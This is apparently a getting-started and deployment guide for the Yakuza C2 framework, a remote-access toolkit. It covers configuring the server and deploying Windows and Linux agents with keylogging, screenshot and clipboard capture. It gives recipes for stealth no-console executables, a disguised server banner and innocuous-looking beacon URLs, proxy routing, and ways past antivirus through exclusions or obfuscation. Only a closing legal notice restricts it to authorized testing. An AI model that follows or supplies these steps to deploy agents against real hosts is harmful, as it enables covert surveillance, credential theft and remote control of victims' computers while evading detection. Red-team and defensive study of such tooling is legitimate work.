---
layout: default
title: "Getting Started & Deployment"
---
This page covers everything needed to install, configure, and run the Yakuza C2 framework — from installing dependencies to deploying agents on target hosts and building standalone executables.

---

## Prerequisites

| Requirement | Details |
|---|---|
| **Python** | 3.8+ (3.9+ recommended) |
| **Package manager** | `pip` |
| **Server OS** | Windows 10+ or Linux (Ubuntu 20.04+, Debian, Arch) |
| **Client OS** | Windows 10+, Linux desktop (GUI client), any Linux (headless client) |
| **Network** | TCP connectivity between clients and server on `PORT` (default `12921`) |

---

## Installation

### 1. Clone the Repository

```bash
git clone https://github.com/davoodya/C2-YakuzaDesign.git
cd C2-YakuzaDesign
```

### 2. Install Dependencies

Two requirement files exist — use the one matching your platform:

```bash
# Linux (server and clients)
pip install -r requirements.txt

# Windows (adds pynput, pyperclip, pywin32)
pip install -r requirements-win.txt
```

Key packages: `requests` (HTTP transport), `cryptography` (Fernet/AES-256), `pyzipper` (encrypted ZIP archives), `colorama` (terminal colors), `inputimeout` (timed operator input), `pillow` (screenshots), `pynput` (keylogging/keyboard control), `pyperclip` (clipboard), `rotate-screen` (display rotation, Windows only).

### 3. Configure `settings.py`

All shared configuration lives in `settings.py`. At minimum, set the server address and review the encryption key before deployment:

```python
PORT = 12921                    # C2 server port (must match on server and clients)
BIND_ADDR = ""                  # Server bind address; "" = all interfaces
C2_SERVER = "192.168.1.100"     # Server IP/hostname that clients connect to
KEY = "U can't touch this!"     # Fernet key source, max 32 chars — CHANGE THIS
ZIP_PASSWORD = b"*--->Red_Team_Winning<---*"  # ZIP archive password (bytes)
DELAY = 3                       # Client reconnection delay in seconds
INPUT_TIMEOUT = None            # Set to 225 for Azure/cloud keep-alive
```

The `KEY` value must be **identical on the server and all clients** — it is compiled into `encryption.py`'s `cipher` object at import time. See [Configuration (settings.py)](Configuration-%28settings.py%29.html) for the full reference and [Encryption (encryption.py)](Encryption-%28encryption.py%29.html) for how the key is padded and used.

---

## Running the Server

Two server variants exist; pick the one matching your operator host OS.

**Windows:**

```bash
python c2_server.py
```

**Linux:**

```bash
python3 c2_server_linux.py
# or
chmod +x c2_server_linux.py
./c2_server_linux.py
```

On startup the server:

1. Creates the `incoming/` and `outgoing/` staging directories if missing
2. Binds a `ThreadingHTTPServer` to `(BIND_ADDR, PORT)`
3. Masquerades as `Apache/4.6.2 (CentOS)` in HTTP response headers
4. Waits for client check-ins and logs each new compromise to `pwned.log`

When a client first connects you will see a notification like `[+] username@hostname(192.168.1.50) has been Pwned`, and an interactive prompt appears when the active client polls for a command. See [Windows Server (c2_server.py)](Windows-Server-%28c2_server.py%29.html), [Linux Server (c2_server_linux.py)](Linux-Server-%28c2_server_linux.py%29.html), and [Operator Console & Session Management](Operator-Console-%26-Session-Management.html).

---

## Deploying Clients

Three agent variants exist — choose based on the target platform:

| Target | Script | Notes |
|---|---|---|
| Windows | `win_client.py` | Full feature set (keylog, screenshot, clipboard, screen rotation, audio) |
| Linux desktop | `linux_client_gui.py` | Requires X11/Wayland display for GUI features |
| Linux server/minimal | `linux_client_headless.py` | No GUI dependencies; file ops and command execution only |

Run directly with Python:

```bash
python win_client.py              # Windows
python3 linux_client_gui.py       # Linux GUI
python3 linux_client_headless.py  # Linux headless
```

Each client immediately begins polling `http://C2_SERVER:PORT/book?isbn=` with its encrypted identity token and retries every `DELAY` seconds until the server responds. See [Windows Client (win_client.py)](Windows-Client-%28win_client.py%29.html) and [Linux Clients (GUI & Headless)](Linux-Clients-%28GUI-%26-Headless%29.html).

---

## Building Standalone Executables

Agents can be compiled to single-file binaries with PyInstaller so targets do not need Python installed.

### Windows

```bash
pip install pyinstaller

# Console build (debugging)
pyinstaller --onefile --name win_client win_client.py

# Stealth build (no console window)
pyinstaller --onefile --noconsole --name win_client win_client.py

# Using the provided spec file
pyinstaller win_client.spec

# UPX-compressed (smaller binary)
pyinstaller --onefile --noconsole --upx-dir=/path/to/upx --name win_client win_client.py
```

### Linux

```bash
pip3 install pyinstaller

pyinstaller --onefile c2_server_linux.py
pyinstaller --onefile linux_client_gui.py
pyinstaller --onefile linux_client_headless.py

# With UPX compression
pyinstaller --onefile --upx-dir=/usr/bin/upx linux_client_headless.py
```

### Cross-Platform via Docker

```bash
# Build Windows exe from Linux
docker run -v "$(pwd):/src" cdrx/pyinstaller-windows "pyinstaller --onefile win_client.py"

# Build Linux binary from Windows
docker run -v "%cd%:/src" cdrx/pyinstaller-linux "pyinstaller --onefile linux_client_headless.py"
```

Prebuilt binaries for Version 1.0.0 (UPX and non-UPX variants, localhost-configured) ship in the `BuildVersions/` directory — see [Compiled Binaries (BuildVersions)](Compiled-Binaries-%28BuildVersions%29.html).

---

## Cloud Hosting Considerations

Cloud providers (Azure, AWS) kill idle HTTP connections. Two settings in `settings.py` mitigate this:

```python
INPUT_TIMEOUT = 225        # Seconds the operator prompt waits before auto-running KEEP_ALIVE_CMD
KEEP_ALIVE_CMD = "whoami"  # Harmless command sent to keep the session alive
```

With `INPUT_TIMEOUT` set, the server uses `inputimeout` for the operator prompt; if no command is typed within the timeout, `KEEP_ALIVE_CMD` is dispatched automatically to prevent the hosting platform from dropping the session.

Optional Tor/proxy routing for clients:

```python
PROXY = {"http": "http://127.0.0.1:8080", "https": "http://127.0.0.1:8080"}
```

---

## Firewall & Network Checklist

- Open the C2 port inbound on the server host:
  - Windows: `netsh advfirewall firewall add rule name="C2 Server" dir=in action=allow protocol=TCP localport=12921`
  - Linux: `sudo ufw allow 12921/tcp`
- Verify `C2_SERVER` in `settings.py` is reachable from target hosts
- Confirm the server is listening: `netstat -an | grep 12921`
- Use `BIND_ADDR = ""` to listen on all interfaces, or a specific IP to restrict binding

---

## Troubleshooting

| Problem | Fix |
|---|---|
| Client won't connect | Check firewall rules, verify `C2_SERVER` IP, confirm server is listening on `PORT` |
| `InvalidToken` / decryption failures | `KEY` must be identical on server and clients, ≤32 chars; rebuild clients after changing it |
| `ModuleNotFoundError` | `pip install -r requirements.txt --force-reinstall` (or `requirements-win.txt` on Windows) |
| AV flags the exe | Add a Defender exclusion, rebuild with different PyInstaller options, or use obfuscation |
| Linux permission errors | `chmod +x` the script; run with `sudo` for keylogging/screenshot features |
| Screenshot fails on Linux | Install `python3-tk python3-dev scrot` (X11) or `grim slurp` (Wayland) |
| Keylogger captures nothing | Requires root on Linux / Administrator on Windows |

---

## Legal Notice

This framework is for **authorized security research only** — penetration testing with written authorization, red team exercises, and lab environments. Unauthorized access to computer systems is illegal. See the `LICENSE` file (MIT) and the README's legal disclaimer.
